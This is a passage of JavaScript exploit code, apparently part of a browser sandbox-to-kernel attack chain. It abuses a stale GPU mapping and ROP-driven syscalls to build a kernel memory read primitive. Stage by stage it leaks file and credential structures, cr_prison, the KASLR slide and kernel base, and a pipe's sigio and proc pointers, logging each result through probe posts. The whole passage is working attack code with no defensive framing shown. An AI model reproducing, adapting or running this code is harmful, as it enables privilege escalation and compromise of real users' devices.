      verdict(`P12FD_FGETFL_MISS|entries=${p12fdEntries.length}|tested=${p12fdTestCount}|cands=${p12fdCandLog}`, 'fail');
      return;
    }
    const p12fdHitFd = p12fdCands[p12fdHit].fd;
    const p12fdHitPages = [];
    for (const c of p12fdCands) {
      if (c.val === p12fdHitVal && c.fd === p12fdHitFd) {
        const e = p12fdEntries[c.ei];
        if (!p12fdHitPages.some((x) => x.i === e.i)) p12fdHitPages.push(e);
      }
    }
    const p12fdWriteEntry = (e, val) => {
      const dst = p12fdPageVa(e.i) + e.s.sampleOff;
      stage_write64(stage_view, p12_src_off, val);
      p12_write_copy_cmd(p12_src_va, dst, 8);
      p12_frame(54, p12GcL, 0xC0108102, p12_sub_va, 0);
      seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    };
    let p12fdActive = p12fdHitPages[p12fdHitPages.length - 1];
    let p12fdActiveFound = false;
    if (p12fdHitPages.length > 1) {
      p12fdWriteEntry(p12fdHitPages[0], p12fdHitPages[0].s.sampleQ0);
      triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
      seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
      triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      if (stage_view.getUint32(RESULT_OFF, true) !== p12fdHitVal) { p12fdActive = p12fdHitPages[0]; p12fdActiveFound = true; }
    }
    if (!p12fdActiveFound && p12fdHitPages.length > 2) {
      p12fdWriteEntry(p12fdHitPages[1], p12fdHitPages[1].s.sampleQ0);
      triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
      seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
      triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      if (stage_view.getUint32(RESULT_OFF, true) !== p12fdHitVal) { p12fdActive = p12fdHitPages[1]; p12fdActiveFound = true; }
    }
    if (!p12fdActiveFound && p12fdHitPages.length > 3) {
      p12fdWriteEntry(p12fdHitPages[2], p12fdHitPages[2].s.sampleQ0);
      triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
      seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
      triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      if (stage_view.getUint32(RESULT_OFF, true) !== p12fdHitVal) { p12fdActive = p12fdHitPages[2]; p12fdActiveFound = true; }
    }
    const p12fdRestoreOthers = p12fdEntries.slice(0, p12fdTestCount).filter((e) => e !== p12fdActive);
    if (p12fdRestoreOthers.length) {
      p12fdRestorePrepList(p12fdRestoreOthers);
      triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    }
    let p12fdActiveRestored = false;
    const p12fdRealFp = p12fdActive.s.sampleQ0;
    const p12fdReadOne = (target) => target - 0x24n;
    p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdRealFp));
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12fdR0 = stage_view.getUint32(RESULT_OFF, true);

    p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdRealFp + 4n));
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12fdR1 = stage_view.getUint32(RESULT_OFF, true);

    p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdRealFp + 0xcn));
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12fdR2 = stage_view.getUint32(RESULT_OFF, true);

    p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdRealFp + 7n));
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12fdR3 = stage_view.getUint32(RESULT_OFF, true);

    p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdRealFp + 0xan));
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12fdR4 = stage_view.getUint32(RESULT_OFF, true);

    const p12fdDec = (r) => ((r & 0x40000) !== 0 ? r : ((r + 1) >>> 0));
    // OFLAGS(word)=word-1 when O_EXEC is clear. If word's low 18 bits are 0,
    // word-1 has O_EXEC set and low18 all ones; a naive inverse picks word-1.
    // Aligned pointers let us resolve: pointer => low3 bits 0, so choose r+1.
    const p12fdDecPtrLow = (r) => {
      let w = p12fdDec(r);
      if ((r & 0x40000) !== 0 && (r & 0x3ffff) === 0x3ffff) w = (r + 1) >>> 0;
      return w;
    };
    // For an unaligned word at A+3, resolve the same ambiguity using the known
    // byte3 of the pointer from the low word.
    const p12fdDecHigh3 = (r, p3) => {
      if ((r & 0x40000) !== 0 && (r & 0x3ffff) === 0x3ffff) {
        return ((r & 0xff) === p3) ? r : ((r + 1) >>> 0);
      }
      return p12fdDec(r);
    };
    const p12fdFData = (BigInt(p12fdDec(p12fdR1)) << 32n) | BigInt(p12fdDec(p12fdR0));
    const p12fdOpsHi = p12fdDec(p12fdR2);
    const p12fdOps0 = (p12fdR3 >>> 8) & 0xff;
    const p12fdOps1 = (p12fdR3 >>> 16) & 0xff;
    const p12fdOps2 = (p12fdR3 >>> 24) & 0xff;
    const p12fdOps2b = p12fdR4 & 0xff;
    const p12fdOps3 = (p12fdR4 >>> 8) & 0xff;
    const p12fdOpsLo = (p12fdOps0 | (p12fdOps1 << 8) | (p12fdOps2 << 16) | (p12fdOps3 << 24)) >>> 0;
    const p12fdFOps = (BigInt(p12fdOpsHi) << 32n) | BigInt(p12fdOpsLo);
    const p12fdLeakInfo = `hitFd=${p12fdHitFd}|activePg=${p12fdActive.i}|found=${p12fdActiveFound ? 1 : 0}|hitPages=${p12fdHitPages.length}|realFp=0x${p12fdRealFp.toString(16)}|raw=${hex32(p12fdR0)},${hex32(p12fdR1)},${hex32(p12fdR2)},${hex32(p12fdR3)},${hex32(p12fdR4)}|fops=0x${p12fdFOps.toString(16)}|fdata=0x${p12fdFData.toString(16)}|f2chk=${p12fdOps2.toString(16)}/${p12fdOps2b.toString(16)}`;
    probePost('p12fd-leak', p12fdLeakInfo);
// Safe post-leak reads: only fields inside struct file/ucred with known-safe
// f_count words at target+4. First f_cred low32 at realFp+0x10 (count word is
// f_cred high32, a nonzero heap pointer half).
const p12fdByte = (w, i) => (w >>> (i * 8)) & 0xff;
p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdRealFp + 0x10n));
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12fdFcLoRaw = stage_view.getUint32(RESULT_OFF, true);
probePost('p12fd-fcredl', `raw=0x${hex32(p12fdFcLoRaw)}`);
// f_cred bytes 3..6 at realFp+0x13: count word at realFp+0x17 starts with
// f_cred byte7 (0xff) followed by f_vnode low bytes (NULL/pointer, nonzero).
p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdRealFp + 0x13n));
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12fdFc3Raw = stage_view.getUint32(RESULT_OFF, true);
const p12fdFcLo = p12fdDecPtrLow(p12fdFcLoRaw);
const p12fdFc3 = p12fdDecHigh3(p12fdFc3Raw, (p12fdFcLo >>> 24) & 0xff);
const p12fdFcP0 = p12fdByte(p12fdFcLo, 0), p12fdFcP1 = p12fdByte(p12fdFcLo, 1);
const p12fdFcP2 = p12fdByte(p12fdFcLo, 2), p12fdFcP3 = p12fdByte(p12fdFcLo, 3);
const p12fdFcP4 = p12fdByte(p12fdFc3, 1), p12fdFcP5 = p12fdByte(p12fdFc3, 2);
const p12fdFcP6 = p12fdByte(p12fdFc3, 3);
const p12fdFcred = (0xffn << 56n) | (BigInt(p12fdFcP6) << 48n) | (BigInt(p12fdFcP5) << 40n) | (BigInt(p12fdFcP4) << 32n) | (BigInt(p12fdFcP3) << 24n) | (BigInt(p12fdFcP2) << 16n) | (BigInt(p12fdFcP1) << 8n) | BigInt(p12fdFcP0);
probePost('p12fd-fcred', `loRaw=0x${hex32(p12fdFcLoRaw)}|lo=0x${hex32(p12fdFcLo)}|r3Raw=0x${hex32(p12fdFc3Raw)}|r3=0x${hex32(p12fdFc3)}|fcred=0x${p12fdFcred.toString(16)}`);
// ucred+0x30 cr_prison: bytes 0..2 via unaligned read at ucred+0x2f
// (count word at ucred+0x33 = [p3,ff,ff,ff] for a static kernel pointer).
p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdFcred + 0x2fn));
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12fdPrARaw = stage_view.getUint32(RESULT_OFF, true);
// cr_prison bytes 3..6 via unaligned read at ucred+0x33 (count word at
// ucred+0x37 = [byte7=0xff, cr_loginclass low bytes], nonzero).
p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdFcred + 0x33n));
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12fdPrBRaw = stage_view.getUint32(RESULT_OFF, true);
const p12fdPrA = p12fdDec(p12fdPrARaw);
const p12fdPrB = p12fdDec(p12fdPrBRaw);
const p12fdPrP0 = p12fdByte(p12fdPrA, 1), p12fdPrP1 = p12fdByte(p12fdPrA, 2);
const p12fdPrP2 = p12fdByte(p12fdPrA, 3), p12fdPrP3 = p12fdByte(p12fdPrB, 0);
const p12fdPrP4 = p12fdByte(p12fdPrB, 1), p12fdPrP5 = p12fdByte(p12fdPrB, 2);
const p12fdPrP6 = p12fdByte(p12fdPrB, 3);
const p12fdPrison = (0xffn << 56n) | (BigInt(p12fdPrP6) << 48n) | (BigInt(p12fdPrP5) << 40n) | (BigInt(p12fdPrP4) << 32n) | (BigInt(p12fdPrP3) << 24n) | (BigInt(p12fdPrP2) << 16n) | (BigInt(p12fdPrP1) << 8n) | BigInt(p12fdPrP0);
const p12fdSlide = p12fdPrison - 0xffffffff82e36fe0n;
const p12fdKBaseCand = 0xffffffff80000000n + p12fdSlide;
const p12fdCredInfo = `fcred=0x${p12fdFcred.toString(16)}|prisonAraw=0x${hex32(p12fdPrARaw)}|prisonA=0x${hex32(p12fdPrA)}|prisonBraw=0x${hex32(p12fdPrBRaw)}|prisonB=0x${hex32(p12fdPrB)}|cr_prison=0x${p12fdPrison.toString(16)}|slide_vs_prison0=0x${p12fdSlide.toString(16)}|kbase_cand=0x${p12fdKBaseCand.toString(16)}`;
probePost('p12fd-prison', p12fdCredInfo);
// Join a decoded low word (bytes p0..p3) and decoded high3 word at A+3
// (bytes p3..p6) into a canonical kernel pointer.
const p12fdJoin = (lo, h3) => (0xffn << 56n) | (BigInt(p12fdByte(h3, 3)) << 48n) | (BigInt(p12fdByte(h3, 2)) << 40n) | (BigInt(p12fdByte(h3, 1)) << 32n) | (BigInt(p12fdByte(lo, 3)) << 24n) | (BigInt(p12fdByte(lo, 2)) << 16n) | (BigInt(p12fdByte(lo, 1)) << 8n) | BigInt(p12fdByte(lo, 0));
// Reconstruct a kernel qword from a low dword read at A and a dword read at A+3.
const p12fdRecon = (rawLo, raw3) => {
  const lo = p12fdDecPtrLow(rawLo);
  const h3 = p12fdDecHigh3(raw3, p12fdByte(lo, 3));
  return p12fdJoin(lo, h3);
};
// Stage 1: free an adjacent active-page fd slot, then pipe2 so its second
// fd lands exactly in that slot (dup2 and F_DUPFD are blocked in WebContent).
const p12fdPipeFdsOff = p12_map_off + 0x2400;
let p12fdTgtOff = p12fdActive.s.sampleOff + 0x30;
let p12fdTgtFd = p12fdHitFd + 1;
if (p12fdTgtOff + 0x18 > 0x1000) {
  p12fdTgtOff = p12fdActive.s.sampleOff - 0x30;
  p12fdTgtFd = p12fdHitFd - 1;
}
if (p12fdTgtOff < 0 || p12fdTgtFd < 0) { if (!p12fdActiveRestored) { p12fdRestorePrepList([p12fdActive]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdActiveRestored = true; } verdict('P12FD_TGTFAIL', 'fail'); return; }
p12_frame(6, p12fdTgtFd, 0, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12fdClsL = stage_view.getUint32(RESULT_OFF, true), p12fdClsH = stage_view.getUint32(RESULT_OFF + 4, true);
stage_write64(stage_view, p12fdPipeFdsOff, 0);
p12_frame(687, stage.backing + p12fdPipeFdsOff, 0, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12fdP2L = stage_view.getUint32(RESULT_OFF, true), p12fdP2H = stage_view.getUint32(RESULT_OFF + 4, true);
const p12fdPRfd = stage_view.getInt32(p12fdPipeFdsOff, true);
const p12fdPWfd = stage_view.getInt32(p12fdPipeFdsOff + 4, true);
probePost('p12fd-pipe2', `tgtFd=${p12fdTgtFd}|tgtOff=0x${p12fdTgtOff.toString(16)}|close=0x${hex32(p12fdClsH)}${hex32(p12fdClsL)}|rv=0x${hex32(p12fdP2H)}${hex32(p12fdP2L)}|rfd=${p12fdPRfd}|wfd=${p12fdPWfd}`);
if (p12fdP2L !== 0 || p12fdP2H !== 0 || p12fdPRfd < 0 || p12fdPWfd < 0) { if (!p12fdActiveRestored) { p12fdRestorePrepList([p12fdActive]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdActiveRestored = true; } verdict('P12FD_PIPE_FAIL|pipe2', 'fail'); return; }
const p12fdSigFd = (p12fdPWfd === p12fdTgtFd) ? p12fdPWfd : ((p12fdPRfd === p12fdTgtFd) ? p12fdPRfd : -1);
if (p12fdSigFd < 0) { if (!p12fdActiveRestored) { p12fdRestorePrepList([p12fdActive]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdActiveRestored = true; } verdict(`P12FD_PIPE_SLOT_FAIL|tgt=${p12fdTgtFd}|rfd=${p12fdPRfd}|wfd=${p12fdPWfd}`, 'fail'); return; }
p12_frame(20, 0, 0, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12fdPid = stage_view.getUint32(RESULT_OFF, true);
stage_view.setUint32(p12fdPipeFdsOff + 8, p12fdPid, true);
p12_frame(54, p12fdSigFd, 0x8004667c, stage.backing + p12fdPipeFdsOff + 8, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12fdOwnL = stage_view.getUint32(RESULT_OFF, true), p12fdOwnH = stage_view.getUint32(RESULT_OFF + 4, true);
probePost('p12fd-sigio-set', `pid=0x${hex32(p12fdPid)}|sigFd=${p12fdSigFd}|ioctl_fiosetown=0x${hex32(p12fdOwnH)}${hex32(p12fdOwnL)}`);
if (p12fdOwnL !== 0 || p12fdOwnH !== 0) { if (!p12fdActiveRestored) { p12fdRestorePrepList([p12fdActive]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdActiveRestored = true; } verdict('P12FD_SIGIO_FAIL|ioctl', 'fail'); return; }
// Stage 2: GPU-read the active page from the stale mapping to obtain the pipe struct file*.
p12_setup_gpu_copy(p12fdPageVa(p12fdActive.i), 0x1000);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12fdGpL = stage_view.getUint32(RESULT_OFF, true), p12fdGpH = stage_view.getUint32(RESULT_OFF + 4, true);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
if (p12fdGpL !== 0 || p12fdGpH !== 0) { if (!p12fdActiveRestored) { p12fdRestorePrepList([p12fdActive]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdActiveRestored = true; } verdict('P12FD_GPU_ACTIVE_FAIL', 'fail'); return; }
const p12fdPipeFp = p12fdU64(p12_dst_off + p12fdTgtOff);
probePost('p12fd-pipe-fp', `pipeFp=0x${p12fdPipeFp.toString(16)}`);
if ((p12fdPipeFp >> 48n) !== 0xffffn) { if (!p12fdActiveRestored) { p12fdRestorePrepList([p12fdActive]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdActiveRestored = true; } verdict('P12FD_PIPE_FP_BAD', 'fail'); return; }
const p12fdPipeInfo = `pid=0x${hex32(p12fdPid)}|rfd=${p12fdPRfd}|wfd=${p12fdPWfd}|setown=0x${hex32(p12fdOwnH)}${hex32(p12fdOwnL)}|tgtFd=${p12fdTgtFd}|tgtOff=0x${p12fdTgtOff.toString(16)}|pipeFp=0x${p12fdPipeFp.toString(16)}`;
probePost('p12fd-pipe-fp-summary', p12fdPipeInfo);
// Stage 3: leak pipe file->f_data, pipe->pipe_sigio, sigio->proc.
p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdPipeFp));
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12fdPdLoRaw = stage_view.getUint32(RESULT_OFF, true);
p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdPipeFp + 3n));
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12fdPd3Raw = stage_view.getUint32(RESULT_OFF, true);
const p12fdPipePtr = p12fdRecon(p12fdPdLoRaw, p12fdPd3Raw);
probePost('p12fd-pipe-data', `fdataLoRaw=0x${hex32(p12fdPdLoRaw)}|r3Raw=0x${hex32(p12fdPd3Raw)}|pipe=0x${p12fdPipePtr.toString(16)}`);
if ((p12fdPipePtr >> 48n) !== 0xffffn) { if (!p12fdActiveRestored) { p12fdRestorePrepList([p12fdActive]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdActiveRestored = true; } verdict('P12FD_PIPE_DATA_BAD', 'fail'); return; }
p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdPipePtr + 0xd8n));
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12fdSgLoRaw = stage_view.getUint32(RESULT_OFF, true);
p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdPipePtr + 0xdbn));
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12fdSg3Raw = stage_view.getUint32(RESULT_OFF, true);
const p12fdSigio = p12fdRecon(p12fdSgLoRaw, p12fdSg3Raw);
probePost('p12fd-pipe-sigio', `loRaw=0x${hex32(p12fdSgLoRaw)}|r3Raw=0x${hex32(p12fdSg3Raw)}|sigio=0x${p12fdSigio.toString(16)}`);
if ((p12fdSigio >> 48n) !== 0xffffn) { if (!p12fdActiveRestored) { p12fdRestorePrepList([p12fdActive]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdActiveRestored = true; } verdict('P12FD_SIGIO_BAD', 'fail'); return; }
// Verify sigio layout: sio_myref (+0x10) must equal &pipe->pipe_sigio,
// and sio_ucred (+0x18) must equal f_cred.
p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdSigio + 0x10n));
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12fdMrLoRaw = stage_view.getUint32(RESULT_OFF, true);
p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdSigio + 0x13n));
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12fdMr3Raw = stage_view.getUint32(RESULT_OFF, true);
const p12fdMyref = p12fdRecon(p12fdMrLoRaw, p12fdMr3Raw);
p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdSigio + 0x18n));
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12fdSuLoRaw = stage_view.getUint32(RESULT_OFF, true);
p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdSigio + 0x1bn));
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12fdSu3Raw = stage_view.getUint32(RESULT_OFF, true);
const p12fdSigUcred = p12fdRecon(p12fdSuLoRaw, p12fdSu3Raw);
const p12fdSigExp = p12fdPipePtr + 0xd8n;
const p12fdSigInfo = `myref=0x${p12fdMyref.toString(16)}|expect=0x${p12fdSigExp.toString(16)}|myref_ok=${p12fdMyref === p12fdSigExp ? 1 : 0}|ucred=0x${p12fdSigUcred.toString(16)}|fcred=0x${p12fdFcred.toString(16)}|ucred_ok=${p12fdSigUcred === p12fdFcred ? 1 : 0}`;
probePost('p12fd-sigio-verify', p12fdSigInfo);
if (p12fdMyref !== p12fdSigExp || p12fdSigUcred !== p12fdFcred) {
  if (!p12fdActiveRestored) { p12fdRestorePrepList([p12fdActive]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdActiveRestored = true; }
  verdict(`P12FD_SIGIO_LAYOUT|${p12fdSigInfo}`, 'fail');
  return;
}
// Stage 4: sigio+0x00 = proc pointer.
p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdSigio));
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12fdPcLoRaw = stage_view.getUint32(RESULT_OFF, true);
p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdSigio + 3n));
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12fdPc3Raw = stage_view.getUint32(RESULT_OFF, true);
const p12fdProc = p12fdRecon(p12fdPcLoRaw, p12fdPc3Raw);
probePost('p12fd-proc', `loRaw=0x${hex32(p12fdPcLoRaw)}|r3Raw=0x${hex32(p12fdPc3Raw)}|proc=0x${p12fdProc.toString(16)}`);
